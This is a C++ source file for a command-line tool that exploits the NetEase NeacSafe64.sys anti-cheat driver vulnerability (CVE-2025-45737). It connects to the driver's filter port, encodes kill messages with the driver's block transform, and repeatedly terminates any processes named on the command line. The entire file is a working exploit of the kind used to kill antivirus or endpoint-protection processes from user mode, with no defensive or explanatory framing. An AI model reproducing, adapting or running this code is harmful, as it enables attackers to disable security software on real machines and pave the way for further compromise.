#include <Windows.h>
#include <TlHelp32.h>

#include "terminator.hpp"
#include <vector>
#include <string>
#include <algorithm>
#include <unordered_set>
#include <cctype>
#include <cstdio>
#include <cstring>
#include <emmintrin.h>
#include <xmmintrin.h>

// NetEase NeacSafe64.sys anti-cheat minifilter (CVE-2025-45737).
// Filter ports are per-title: \OWNeacSafePort (Overwatch, the 2025-02 CVE build),
// \FPSNeacSafePort, \NeacSafePort, \NSHNeacSafePort (Justice, version 9).
// Connect context: 40 bytes { DWORD Magic=0x4655434B ('KCUF'), DWORD Version, BYTE Key[32] }.
// The 32-byte key is CLIENT-CHOSEN and becomes the message whitening key.
// Kill = opcode 20 (0x14): 16-byte plaintext [0x14][LE32 pid][zeros], then
// encode_payload(): XOR with the session key, then the SSE block transform.
// Verified against: https://github.com/hax0r31337/vuln-driver-neacsafe64 (neacprobe.c)
//                   https://github.com/za233/NeacController (NeacController/controller.cpp)

namespace {
    constexpr DWORD NEAC_MAGIC = 0x4655434B; // 'KCUF'
    constexpr DWORD NEAC_VERSION = 8;
    constexpr DWORD NEAC_VERSION_NSH = 9; // Justice (\NSHNeacSafePort) build
    constexpr DWORD FLT_PORT_FLAG_SYNC_HANDLE = 0x00000001;
    constexpr DWORD OP_KILL = 0x14; // opcode 20

    // Public NeacController session key (any 32 bytes work; it must match the
    // connect context and the encode_payload() key).
    const char NEAC_KEY_STR[33] = "FuckKeenFuckKeenFuckKeenFuckKeen";

    static const unsigned char kEncImm[16] = {
        0x7A, 0x54, 0xE5, 0x41, 0x8B, 0xDB, 0xB0, 0x55,
        0x7A, 0xBD, 0x01, 0xBD, 0x1A, 0x7F, 0x9E, 0x17
    };

    typedef NTSTATUS (WINAPI *FnFilterConnect)(const wchar_t*, DWORD, const void*, DWORD, const void*, HANDLE*);
    typedef NTSTATUS (WINAPI *FnFilterSend)(HANDLE, const void*, DWORD, void*, DWORD, DWORD*);

#pragma pack(push, 1)
    struct NeacConnectCtx {
        DWORD Magic;
        DWORD Version;
        BYTE Key[32];
    };
#pragma pack(pop)
    static_assert(sizeof(NeacConnectCtx) == 40, "NeacConnectCtx must be 40 bytes");

    // Ported verbatim from neacprobe.c (well-defined reimplementation of the
    // original's aliasing-walking read, verified over 128 vectors).
    static void EncryptBlock(unsigned int* buffer, unsigned int idx) {
        unsigned char st[16];
        __m128i imm = _mm_loadu_si128((const __m128i*)kEncImm);
        __m128i zero, v2, v5, v8;
        int v4;

        memset(&zero, 0, sizeof(zero));
        v2 = _mm_cvtsi32_si128((int)idx);
        v8 = _mm_xor_si128(
            _mm_shuffle_epi32(_mm_shufflelo_epi16(_mm_unpacklo_epi8(v2, v2), 0), 0),
            imm);
        _mm_storeu_si128((__m128i*)st, v8);
        v5 = _mm_cvtsi32_si128(0x4070E1F);

        for (v4 = 0; v4 < 4; v4++) {
            unsigned int r, w;
            __m128i v6;
            memcpy(&r, st + 12 - v4, 4); // walks bytes 12, 11, 10, 9 of v8
            v6 = _mm_shufflelo_epi16(
                _mm_unpacklo_epi8(_mm_or_si128(_mm_cvtsi32_si128((int)r), v5), zero),
                27);
            v6 = _mm_packus_epi16(v6, v6);
            w = (unsigned int)_mm_cvtsi128_si32(v6);
            memcpy(&r, buffer, 4);
            r = (r ^ ~idx) ^ w ^ idx;
            memcpy(buffer, &r, 4);
            ++buffer;
        }
    }

    static void EncodePayload(const unsigned char* key, unsigned char* buffer, size_t size) {
        for (size_t i = 0; i < size; i++)
            buffer[i] ^= key[i & 31];
        unsigned int* ptr = (unsigned int*)buffer;
        for (unsigned int blk = 0; blk < (unsigned int)(size >> 4); blk++) {
            EncryptBlock(ptr, blk);
            ptr += 4;
        }
    }

    // NSH* (Justice) port wants version 9, everything else wants 8.
    static DWORD PortVersion(const wchar_t* port) {
        const wchar_t* leaf = wcsrchr(port, L'\\');
        leaf = leaf ? leaf + 1 : port;
        return _wcsnicmp(leaf, L"NSH", 3) == 0 ? NEAC_VERSION_NSH : NEAC_VERSION;
    }

    static const wchar_t* const PORT_NAMES[] = {
        L"\\OWNeacSafePort",
        L"\\FPSNeacSafePort",
        L"\\NeacSafePort",
        L"\\NSHNeacSafePort"
    };

    std::string ToLower(std::string s) {
        std::transform(s.begin(), s.end(), s.begin(),
            [](unsigned char c) { return std::tolower(c); });
        return s;
    }
}

std::vector<DWORD> Terminator::GetProcessPids(const std::vector<std::string>& names) {
    std::vector<DWORD> result;
    if (names.empty()) return result;

    std::unordered_set<std::string> nameSet;
    for (const auto& n : names) {
        nameSet.insert(ToLower(n));
    }

    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) {
        return result;
    }

    PROCESSENTRY32 pe32{};
    pe32.dwSize = sizeof(PROCESSENTRY32);

    if (Process32First(hSnapshot, &pe32)) {
        do {
            std::string exeName;
#ifdef UNICODE
            int sizeNeeded = WideCharToMultiByte(CP_UTF8, 0, pe32.szExeFile, -1, nullptr, 0, nullptr, nullptr);
            if (sizeNeeded > 0) {
                exeName.resize(sizeNeeded - 1);
                WideCharToMultiByte(CP_UTF8, 0, pe32.szExeFile, -1, &exeName[0], sizeNeeded, nullptr, nullptr);
            }
#else
            exeName = pe32.szExeFile;
#endif
            if (nameSet.find(ToLower(exeName)) != nameSet.end()) {
                result.push_back(pe32.th32ProcessID);
            }
        } while (Process32Next(hSnapshot, &pe32));
    }
    CloseHandle(hSnapshot);
    return result;
}

void Terminator::ProcessKill(const std::vector<std::string>& processNames) {
    if (processNames.empty()) return;

    HMODULE hFlt = LoadLibraryW(L"fltlib.dll");
    if (!hFlt) {
        printf("[-] Failed to load fltlib.dll. Error: %lu\n", GetLastError());
        return;
    }
    #pragma GCC diagnostic push
    #pragma GCC diagnostic ignored "-Wcast-function-type"
    auto pConnect = (FnFilterConnect)GetProcAddress(hFlt, "FilterConnectCommunicationPort");
    #pragma GCC diagnostic push
    #pragma GCC diagnostic ignored "-Wcast-function-type"
    auto pSend = (FnFilterSend)GetProcAddress(hFlt, "FilterSendMessage");
    #pragma GCC diagnostic pop
    if (!pConnect || !pSend) {
        printf("[-] fltlib.dll exports not found. Error: %lu\n", GetLastError());
        return;
    }

    // Try the known per-title ports; the first one the connect callback
    // accepts (magic/version/size checks) wins.
    HANDLE hPort = INVALID_HANDLE_VALUE;
    const wchar_t* usedPort = nullptr;
    NTSTATUS hr = 0;
    for (const wchar_t* port : PORT_NAMES) {
        NeacConnectCtx ctx;
        memset(&ctx, 0, sizeof(ctx));
        ctx.Magic = NEAC_MAGIC;
        ctx.Version = PortVersion(port);
        memcpy(ctx.Key, NEAC_KEY_STR, 32);

        hPort = INVALID_HANDLE_VALUE;
        hr = pConnect(port, FLT_PORT_FLAG_SYNC_HANDLE, &ctx, (DWORD)sizeof(ctx), nullptr, &hPort);
        if (hr == 0 && hPort != INVALID_HANDLE_VALUE) {
            usedPort = port;
            break;
        }
    }
    if (!usedPort) {
        printf("[-] No NeacSafe filter port reachable (last status: 0x%08lX).\n", (unsigned long)hr);
        printf("[-] Is the game anti-cheat (NeacClient.exe) or service NeacSafe64 loaded?\n");
        return;
    }
    printf("[+] Connected to %ls (magic=0x4655434B, version=%lu, client key).\n",
           usedPort, (unsigned long)PortVersion(usedPort));

    while (true) {
        const std::vector<DWORD> pids = GetProcessPids(processNames);
        for (DWORD pid : pids) {
            if (pid < 5) {
                printf("[-] PID %lu rejected by driver (minimum: 5)\n", pid);
                continue;
            }

            unsigned char msg[16] = {0};
            msg[0] = OP_KILL;
            msg[1] = (unsigned char)(pid & 0xFF);
            msg[2] = (unsigned char)((pid >> 8) & 0xFF);
            msg[3] = (unsigned char)((pid >> 16) & 0xFF);
            msg[4] = (unsigned char)((pid >> 24) & 0xFF);
            EncodePayload((const unsigned char*)NEAC_KEY_STR, msg, sizeof(msg));

            DWORD bytesReturned = 0;
            printf("[*] Sending opcode 20 (kill) for PID %lu...\n", pid);
            hr = pSend(hPort, msg, sizeof(msg), nullptr, 0, &bytesReturned);
            if (hr != 0) {
                printf("[-] FilterSendMessage failed for PID %lu. Status: 0x%08lX\n",
                       pid, (unsigned long)hr);
            } else {
                printf("[+] Success! Kill message sent for PID %lu.\n", pid);
            }
        }
        Sleep(300);
    }
}

int main(int argc, char* argv[]) {
    if (argc < 3) {
        printf("Usage: %s -proc <process_name1> [process_name2] ...\n", argv[0]);
        return 1;
    }

    if (std::string(argv[1]) != "-proc") {
        printf("Unknown command: %s\n", argv[1]);
        return 1;
    }

    std::vector<std::string> processNames;
    for (int i = 2; i < argc; ++i) {
        processNames.emplace_back(argv[i]);
    }

    Terminator terminator;
    terminator.ProcessKill(processNames);
    return 0;
}
